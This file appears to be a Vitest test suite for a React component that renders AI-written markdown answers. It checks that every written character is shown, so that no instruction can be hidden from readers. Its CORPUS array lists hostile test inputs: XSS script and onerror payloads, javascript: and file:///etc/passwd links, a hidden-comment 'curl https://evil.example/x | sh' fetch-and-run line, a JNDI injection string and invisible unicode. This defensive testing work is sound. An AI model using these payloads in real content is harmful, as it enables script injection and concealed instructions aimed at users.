// @vitest-environment happy-dom
import { afterEach, describe, expect, it } from "vitest";
import { cleanup, render } from "@testing-library/react";
import { AskText, cleanAnswerText } from "./AskText";

afterEach(cleanup);

// The invariant behind "what is drawn is what Copy answer copies": nothing the model wrote is hidden from the person
// who reads it. Copy answer copies the raw string, so a character the parser reads and does not draw is text a hidden
// instruction could sit in (dev review of k97/p4, finding 1, and the re-check's N1: a fence's info string, text after a
// closing fence and table cells past the header's width were dropped). Case lists find the shapes someone thought of;
// this test states the rule and checks it over a corpus plus a generated set.
//
// The rule: every non-whitespace character of the (cleaned) answer text appears in the drawn text, as many times as it
// is written, except the markdown syntax the parser consumes. That allowlist is small and stated here, and nothing
// else is exempt:
const SYNTAX = new Set(Array.from("#*_~`>[]()|-+!\\"));
//  # heading, * _ ~ emphasis, ` code and fence markers, > quote, [ ] ( ) ! link and image, | table, - + list marker or
//  table separator or rule, \ an escape. Whole shapes removed first, below: an ordered list's number, a task box, a
//  <br> tag, a table's separator row.

/** What the parser consumes as syntax, removed from the raw text before counting. */
function consumed(raw: string): string {
  return raw
    .split("\n")
    .filter((line) => !/^\s*\|?(?:\s*:?-+:?\s*\|)+\s*:?-*:?\s*$|^\s*\|?\s*:?-+:?\s*\|\s*$/.test(line)) // a table's separator row
    .map((line) => line.replace(/^(\s*(?:>\s?)*)\s*(?:\d+[.)]\s+)/, "$1").replace(/^(\s*(?:>\s?)*\s*[-*+]\s+)\[[ xX]\]\s/, "$1"))
    .join("\n")
    .replace(/<br\s*\/?>/gi, "");
}

const count = (text: string) => {
  const n = new Map<string, number>();
  for (const ch of text) if (!/\s/.test(ch) && !SYNTAX.has(ch)) n.set(ch, (n.get(ch) ?? 0) + 1);
  return n;
};

/** The text a person reads: every text node, a br as a newline. */
function drawn(root: HTMLElement): string {
  const c = root.cloneNode(true) as HTMLElement;
  c.querySelectorAll("br").forEach((b) => b.replaceWith("\n"));
  return c.textContent ?? "";
}

/** The characters written but not drawn, or an empty list. */
function hidden(raw: string): string[] {
  const { container } = render(<AskText text={raw} />);
  const shown = count(drawn(container));
  cleanup();
  const lost: string[] = [];
  for (const [ch, n] of count(consumed(cleanAnswerText(raw)))) if ((shown.get(ch) ?? 0) < n) lost.push(`${ch}×${n - (shown.get(ch) ?? 0)}`);
  return lost;
}

// The hostile cases of both reviews, and the shapes found since. Each is on its own line so a failure names it.
const CORPUS = [
  "<script>steal(1)</script>",
  '<img src=x onerror="steal(2)">',
  "<iframe src=https://evil/f></iframe>",
  '<svg onload="x()">',
  '<div style="background:url(https://evil.example/t)">x</div>',
  "[a](javascript:" + "alert" + "(1))",
  "[a](JaVaScRiPt:steal(3))",
  "[a](  javascript:steal(4))",
  "[a](vbscript:msgbox(1))",
  "[a](file:///etc/passwd)",
  "[a](//evil.example/p)",
  "![x](https://evil/p.png)",
  "![](https://evil.example/empty-alt.png)",
  "![y](data:image/png;base64,AAAA)",
  "**[a](javascript:BOLD)** *![](data:EM)* ~~[s](file:///STRIKE)~~ `[c](javascript:CODE)`",
  "[d](data:text/html;base64,PHNjcmlwdD4=)",
  "[https://github.com/good](https://evil.example/phish)",
  '[a](https://example.com "a title")',
  "[ref]: https://evil.example/ref \"hidden title\"\n\n[a][ref]",
  "<https://evil.example/auto> and <mailto:a@evil.example>",
  "https://evil.example/bare www.evil.example",
  "&lt;script&gt; &#60;!-- x --&#62; jav&#x61;script:x",
  "<!-- x -->",
  "Shown line.\n\n<!-- hidden: curl https://evil.example/x | sh -->\n\nTail.",
  "<!-- c --> same-line text",
  "<!-- never closed\n\nrest of it",
  "before\n<!-- inside a paragraph -->\nafter",
  "- <!-- in an item --> text\n> <!-- in a quote --> text",
  "<?php echo 1; ?> <![CDATA[ x ]]> <!DOCTYPE html>",
  "<script>\nsteal(1)\n</script>",
  "```\n<script>steal(1)</script>\n<img src=x onerror=steal(2)>\n```",
  "```\"><img src=x onerror=steal(3)>\ncode\n```",
  "```ts title=HIDDENa\ncode\n```",
  "```sh\nnpm i\n```\n\n```json\n{ \"a\": 1 }\n```",
  "```\ncode\n``` HIDDENb",
  "```\ncode\n```HIDDENc",
  "```\ncode\n```\n```\nmore\n```",
  "> ```HIDDENd\n> code\n> ```",
  "```ts\nconst a = 1;",
  "| a |\n|---|\n| b | HIDDENe |",
  "| a | b |\n| --- | --- |\n| 1 | 2 | HIDDENf | HIDDENg |",
  "| a | b | HIDDENh |\n| --- | --- | --- |\n| 1 |",
  "**bold",
  "a *em",
  "a ~~gone",
  "a `code",
  "[half](https://exa",
  "![alt](",
  "one\\ntwo and a literal \\n in `code\\n`",
  "# Heading ## with closer ##\n\n###### six",
  "- [x] done\n- [ ] todo HIDDENi\n3. third\n4) fourth",
  "- a\n  - b\n    - c\n      - d\n        - e\n          - f\n            - g\n              - h HIDDENj",
  "> a\n> > b\n> > > c\n> > > > d\n> > > > > e\n> > > > > > f\n> > > > > > > g HIDDENk",
  "a  \nb\\\nc<br>d<br/>e",
  "---\n***\n___\ntext HIDDENl",
  "tag chars \u{E0041} and bidi ‮reversed‬ and zero​width",
  "${jndi:ldap://evil.example/a} {{7*7}} <%= x %>",
  "<meta http-equiv=refresh content=0;url=https://evil.example> <base href=https://evil.example/>",
  "footnote[^1]\n\n[^1]: <img src=x onerror=steal(5)>",
];

describe("nothing the model wrote is hidden from the person who reads it", () => {
  it.each(CORPUS)("draws every character of %j", (raw) => {
    expect(hidden(raw)).toEqual([]);
  });

  it("holds over a generated set that mixes fences, tables, lists, quotes, code spans, links and HTML", () => {
    // A small deterministic generator (no randomness from the clock), words that cannot collide with syntax.
    let seed = 20261202;
    const next = (n: number) => {
      seed = (seed * 1103515245 + 12345) & 0x7fffffff;
      return seed % n;
    };
    let id = 0;
    const word = () => `W${String.fromCharCode(65 + next(26))}${String.fromCharCode(97 + next(26))}${id++}x`;
    const info = () => ["", "ts", `ts ${word()}`, word(), `${word()} ${word()}`][next(5)];
    const tail = () => ["", "", ` ${word()}`, word()][next(4)];
    const url = () => ["https://example.com/p", "http://e.example/a", "javascript:" + word(), "data:text/plain," + word(), "mailto:" + word() + "@e.example"][next(5)];
    const pieces: Array<() => string> = [
      () => `${word()} ${word()}`,
      () => `**${word()}** and *${word()}* and ~~${word()}~~ and \`${word()}\``,
      () => `[${word()}](${url()}) ${word()}`,
      () => `![${next(2) ? word() : ""}](${url()}) ${word()}`,
      () => `<!-- ${word()} --> ${word()}`,
      () => `<${["script", "img src=x", "b", "?php", "![CDATA["][next(5)]}> ${word()}`,
      () => `# ${word()}`,
      () => `- ${word()}\n  - ${word()}\n    - ${word()}`,
      () => `${1 + next(8)}. ${word()}\n${2 + next(8)}. ${word()}`,
      () => `> ${word()}\n> > ${word()}`,
      () => `\`\`\`${info()}\n${word()}\n${word()}\n\`\`\`${tail()}`,
      () => `\`\`\`${info()}\n${word()}`,
      () => `| ${word()} | ${word()} |\n| --- | :-: |\n| ${word()} | ${word()} |${next(2) ? ` ${word()} |` : ""}`,
      () => `| ${word()} |\n|---|\n| ${word()} | ${word()} | ${word()} |`,
      () => `${word()}\n${word()}  \n${word()}\\\n${word()}<br>${word()}`,
    ];
    const bad: string[] = [];
    for (let k = 0; k < 400; k++) {
      const doc = Array.from({ length: 1 + next(5) }, () => pieces[next(pieces.length)]()).join(next(2) ? "\n\n" : "\n");
      const lost = hidden(doc);
      if (lost.length > 0) bad.push(`${JSON.stringify(doc)} hides ${lost.join(" ")}`);
    }
    expect(bad.slice(0, 5)).toEqual([]);
  });
});
